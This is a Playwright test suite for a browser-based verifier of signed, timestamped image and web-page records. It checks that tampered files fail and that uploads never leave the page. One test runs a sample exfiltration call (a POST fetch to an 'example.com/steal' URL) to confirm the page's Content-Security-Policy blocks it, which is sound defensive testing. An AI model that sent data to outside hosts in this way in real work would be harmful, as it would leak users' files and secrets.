"""
The static verifier page, driven in a real browser.

Proves the claim the page makes: files are processed locally and never sent anywhere. Every network
request the page makes is captured; the only ones allowed are GETs for the page's own assets and for
public block headers (answered here by a fake, so nothing touches the internet), none with a body.

Skips when Playwright, an installed Chrome/Edge, the built page (``cd web && npm run build:verifier``)
or the vectors (``python scripts/make_verifier_vectors.py``) are missing.
"""

from __future__ import annotations

import base64
import functools
import http.server
import json
import threading
from pathlib import Path

import pytest

sync_api = pytest.importorskip("playwright.sync_api")

ROOT = Path(__file__).resolve().parent.parent
DIST = ROOT / "web" / "dist-verifier"
VECTORS = ROOT / "web" / "test" / "vectors.json"

pytestmark = pytest.mark.skipif(
    not (DIST / "index.html").exists() or not VECTORS.exists(),
    reason="build the verifier (cd web && npm run build:verifier) and the vectors first",
)

EXPLORER_HOSTS = ("blockstream.info", "mempool.space")


class _Quiet(http.server.SimpleHTTPRequestHandler):
    def log_message(self, format, *args):  # noqa: A002 - signature mandated by the base class
        pass


@pytest.fixture(scope="module")
def site():
    handler = functools.partial(_Quiet, directory=str(DIST))
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{server.server_address[1]}"
    server.shutdown()


@pytest.fixture(scope="module")
def browser():
    with sync_api.sync_playwright() as pw:
        for channel in ("chrome", "msedge"):
            try:
                b = pw.chromium.launch(channel=channel)
                break
            except Exception:  # noqa: BLE001
                b = None
        if b is None:
            pytest.skip("no installed Chrome or Edge for Playwright")
        yield b
        b.close()


@pytest.fixture(scope="module")
def vectors():
    return json.loads(VECTORS.read_text(encoding="utf-8"))


def _open(browser, site, vectors):
    page = browser.new_page()
    seen: list[dict] = []

    def handle(route, request):
        host = request.url.split("/")[2]
        seen.append({"url": request.url, "method": request.method, "body": request.post_data_buffer})
        if any(host.startswith(h) for h in EXPLORER_HOSTS):
            if "/block-height/" in request.url:
                route.fulfill(status=200, body="a" * 64, headers={"access-control-allow-origin": "*"})
            else:
                route.fulfill(status=200, body=vectors["header_hex"], headers={"access-control-allow-origin": "*"})
        elif host.startswith("127.0.0.1"):
            route.continue_()
        else:
            route.abort()

    page.route("**/*", handle)
    page.goto(site + "/index.html")
    return page, seen


def _wait_for(page, verdict: str) -> str:
    page.wait_for_selector(f'#result[data-verdict="{verdict}"]:not([hidden])')
    return page.inner_text("#result")


def test_verified_record_and_image_never_leave_the_page(browser, site, vectors, tmp_path):
    record = tmp_path / "record.json"
    record.write_text(json.dumps(vectors["records"]["signed_attested"]))
    image = tmp_path / "photo.png"
    image_bytes = base64.b64decode(vectors["image_b64"])
    image.write_bytes(image_bytes)

    page, seen = _open(browser, site, vectors)
    page.set_input_files("#files", [str(image), str(record)])
    text = _wait_for(page, "verified")
    assert "The record is genuine, and this is the exact file it describes." in text
    assert "byte for byte" in text

    own = [r for r in seen if r["url"].startswith(site)]
    explorers = [r for r in seen if any(h in r["url"] for h in EXPLORER_HOSTS)]
    assert own and explorers
    assert len(own) + len(explorers) == len(seen), "request to an unexpected host"
    for r in seen:
        assert r["method"] in ("GET", "HEAD")
        assert not r["body"]
        assert image_bytes[:32] not in r["url"].encode()
    page.click("#network summary")
    assert "blockstream.info" in page.inner_text("#netlog")
    assert page.inner_text("#netcount") == f"{len(explorers)} requests"
    page.close()


def test_a_proof_zip_from_the_app_verifies_as_it_is(browser, site, tmp_path):
    """The file a recipient actually gets: exported by the app, dropped in without unpacking."""
    pytest.importorskip("opentimestamps")
    from src.config import Settings
    from src.library import LibraryService
    from src.library.export import proof_bundle
    from test_library import FakeBitcoin, jpeg, scene

    bitcoin = FakeBitcoin()
    bitcoin.mined = True
    settings = Settings(root=tmp_path, ots_calendars="https://calendar.example")
    library = LibraryService(settings, calendar_factory=bitcoin.calendar, header_fetcher=bitcoin.header)
    library.create_key()
    library.save_preferences({"signer_name": "Mara Lindqvist"})
    added = library.add_image(
        jpeg(scene(1)), filename="Hafen S\u00fcd.jpg", note="First light", sign=True, timestamp=True
    )
    row = library.refresh(added.record["id"])
    signer = library.describe_signer(row["signer_key"])
    proof = proof_bundle(row, library.record_of(row), signer, library.store.preview(row["id"]), library.original(row))
    path = tmp_path / "proof.zip"
    path.write_bytes(proof)

    page, _ = _open(browser, site, {"header_hex": bitcoin.header(0).hex()})
    page.set_input_files("#files", str(path))
    text = _wait_for(page, "verified")
    assert "The record is genuine, and this is the exact file it describes." in text
    assert "Existed by 9 October 2025" in text
    assert "Mara Lindqvist" in text and "First light" in text
    page.click("#expect summary")
    page.fill("#pin", signer["public_key"])
    page.wait_for_selector("text=It is the key you expected.")
    page.close()


def test_the_proof_of_a_finding_verifies_and_a_swapped_page_does_not(browser, site, tmp_path):
    """What a website's abuse desk receives, straight from the program's built-in example."""
    pytest.importorskip("opentimestamps")
    from src.cases import CaseService
    from src.config import Settings
    from src.library import LibraryService
    from src.library.export import finding_bundle
    from test_cases import PixelEngine, search
    from test_library import FakeBitcoin

    bitcoin = FakeBitcoin()
    bitcoin.mined = True
    settings = Settings(root=tmp_path, ots_calendars="https://calendar.example")
    library = LibraryService(settings, calendar_factory=bitcoin.calendar, header_fetcher=bitcoin.header)
    cases = CaseService(settings, library, engine_factory=PixelEngine)
    case = cases.open_example()
    found = next(e for e in search(cases, case).values() if e.matched)
    cases.answer(case, found.key, "me")
    kept = cases.keep(case, found.key, timestamp=True)[0].record_id
    cases.shutdown()
    row = library.refresh(kept)
    files = {name: library.evidence(kept, name) for name in ("page.warc.gz", "comparison.jpg")}
    record = library.record_of(row)

    good, bad = tmp_path / "proof.zip", tmp_path / "swapped.zip"
    good.write_bytes(finding_bundle(row, record, "<p>summary</p>", files))
    bad.write_bytes(finding_bundle(row, record, "", {**files, "page.warc.gz": files["page.warc.gz"] + b"x"}))
    page, _ = _open(browser, site, {"header_hex": bitcoin.header(0).hex()})
    page.set_input_files("#files", str(good))
    text = _wait_for(page, "verified")
    assert "The record is genuine, and this is the saved page it describes." in text
    assert "Made from the built-in example" in text and record["payload"]["match"]["matched_url"] in text
    assert "There is no second, independent copy." in text
    assert page.locator(".wax .half").count() == 0
    page.set_input_files("#files", str(bad))
    text = _wait_for(page, "failed")
    assert "The saved page was changed, or belongs to another record." in text
    assert page.locator(".wax .half").count() == 2, "the seal is drawn broken"
    page.close()


def test_tampered_record_shows_failed(browser, site, vectors, tmp_path):
    forged = json.loads(json.dumps(vectors["records"]["signed_attested"]))
    forged["payload"]["note"] = "edited after signing"
    record = tmp_path / "forged.json"
    record.write_text(json.dumps(forged))
    page, _ = _open(browser, site, vectors)
    page.set_input_files("#files", str(record))
    text = _wait_for(page, "failed")
    assert "changed after it was sealed" in text
    assert "edited after signing" not in text, "claims from a broken record must not be repeated"
    page.close()


def test_wrong_image_and_pinned_key(browser, site, vectors, tmp_path):
    record = tmp_path / "r.json"
    record.write_text(json.dumps(vectors["records"]["signed_attested"]))
    other = tmp_path / "other.png"
    other.write_bytes(base64.b64decode(vectors["image_b64"]) + b"x")
    page, _ = _open(browser, site, vectors)
    page.set_input_files("#files", str(record))
    assert "no image was compared" in _wait_for(page, "verified")
    page.set_input_files("#files", str(other))
    assert "This is not the file the record describes." in _wait_for(page, "failed")
    page.click("text=Remove >> nth=1")
    _wait_for(page, "verified")
    page.click("#expect summary")
    page.fill("#pin", "11" * 32)
    assert "not signed by the key you expected" in _wait_for(page, "failed")
    page.close()


def test_page_cannot_reach_other_hosts_even_if_asked(browser, site, vectors):
    page, _ = _open(browser, site, vectors)
    result = page.evaluate(
        "fetch('https://example.com/steal', {method:'POST', body:'x'}).then(() => 'sent', () => 'blocked')"
    )
    assert result == "blocked"  # the Content-Security-Policy forbids it
    page.close()
